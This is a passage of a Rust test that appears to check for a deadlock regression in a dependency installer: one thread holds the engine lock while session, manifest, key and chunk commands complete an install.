        let started = std::time::Instant::now();
        let waiter = std::thread::spawn(move || {
            let _engine_guard = ext_a.lock().unwrap();
            request_and_wait_shared(&mgr_a, id)
        });
        std::thread::sleep(std::time::Duration::from_millis(200));
        // Thread B (main): drive the real wire commands; the dep_chunk
        // install must complete while the engine lock is held by A.
        let r1 = handle_dep_command(&format!("dep_session_key|{}", BASE64.encode(session)), 1);
        assert!(matches!(r1, DispatchResult::Reply(_, _, 0, _)), "session key");
        let r2 = handle_dep_command(&format!("dep_manifest|{}", BASE64.encode(manifest_json.as_bytes())), 2);
        assert!(matches!(r2, DispatchResult::Reply(_, _, 0, _)), "manifest");
        let r3 = handle_dep_command(&format!("dep_key|{}", BASE64.encode(key_msg.as_bytes())), 3);
        assert!(matches!(r3, DispatchResult::Reply(_, _, 0, _)), "key");
        let r4 = handle_dep_command(&format!("dep_chunk|{}", chunk_args), 4);
        assert!(matches!(r4, DispatchResult::Reply(_, _, 0, _)), "chunk");
        let waited = waiter.join().expect("waiter thread panicked");
        assert!(waited.is_ok(), "fetch waiter did not wake: {:?}", waited);
        assert!(
            started.elapsed() < std::time::Duration::from_secs(6),
            "install blocked on the engine lock (deadlock regression): {:?}",
            started.elapsed()
        );
        {
            let m = mgr_arc.lock().unwrap();
            assert!(m.is_installed(id));
        }
        // The fetch waiter wakes with the surface already published: its
        // retry sees the dep's dynamic layer (spot-check via a fresh sync).
        let mut em = ext.lock().unwrap();
        let out = em.run_script("dep_deadlockdep_run(\"run\")", vec![String::new()]);
        assert!(
            out.contains("deadlock-ok"),
            "dep dispatch through the dynamic layer failed: {}",
            out
        );
        // Restore global state.
        let mut m = mgr_arc.lock().unwrap();
        let _ = m.purge("all");
        m.cfg.fetch_timeout = old_timeout;
    }

}
